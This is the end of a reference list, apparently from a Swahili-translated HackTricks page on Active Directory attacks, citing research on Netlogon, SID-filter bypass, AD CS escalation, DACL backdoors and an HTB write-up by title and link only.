- [8] [ThatTotallyRealMyth/Impacket-IoCs – Kuchambua Impacket](https://github.com/ThatTotallyRealMyth/Impacket-IoCs)
- [9] [rub-softsec/onelogon - Onelogon: Kutwaa Akaunti za Active Directory kupitia Netlogon](https://github.com/rub-softsec/onelogon)
- [10] [Microsoft - Jinsi ya kudhibiti mabadiliko katika miunganisho salama ya chaneli ya Netlogon yanayohusishwa na CVE-2020-1472](https://support.microsoft.com/en-us/topic/how-to-manage-the-changes-in-netlogon-secure-channel-connections-associated-with-cve-2020-1472-f7e8cc17-0309-1d6a-304e-5ba73cd1a11e)
- [11] [Safari ya kuchunguza vipindi batili vilivyosahaulika na violesura vya MS-RPC](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2024/05/22190247/A-journey-into-forgotten-Null-Session-and-MS-RPC-interfaces.pdf)
- [12] [Kichujio cha SID kama mpaka wa usalama kati ya vikoa? (Sehemu ya 4) - Utafiti wa kukwepa uchujaji wa SID](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)
- [13] [Kichujio cha SID kama mpaka wa usalama kati ya vikoa? (Sehemu ya 5) - Hujuma ya uaminifu ya Golden GMSA - kutoka kikoa tanzu hadi kikoa kikuu](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-5)
- [14] [Kichujio cha SID kama mpaka wa usalama kati ya vikoa? (Sehemu ya 6) - Hujuma ya uaminifu kupitia mabadiliko ya schema - kutoka kikoa tanzu hadi kikoa kikuu](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-6)
- [15] [Kuanzia DA hadi EA kwa kutumia ESC5](https://specterops.io/blog/2023/05/16/from-da-to-ea-with-esc5/)
- [16] [Kupanda kutoka kwa wasimamizi wa kikoa tanzu hadi wasimamizi wa biashara ndani ya dakika 5 kwa kutumia vibaya AD CS, mwendelezo](https://www.pkisolutions.com/escalating-from-child-domains-admins-to-enterprise-admins-in-5-minutes-by-abusing-ad-cs-a-follow-up/)
- [17] [ACE Iliyofichwa: Kubuni Milango ya Nyuma ya DACL za Active Directory](https://specterops.io/assets/resources/an_ace_up_the_sleeve.pdf)
- [18] [Msimbo chanzo wa moduli ya NetExec pre2k](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/pre2k.py)
- [19] [Microsoft ADSchema - Sifa ya msDS-GroupMSAMembership](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [20] [0xdf - HTB Mporaji](https://0xdf.gitlab.io/2026/09/05/htb-pirate.html)
{{#include ../../banners/hacktricks-training.md}}
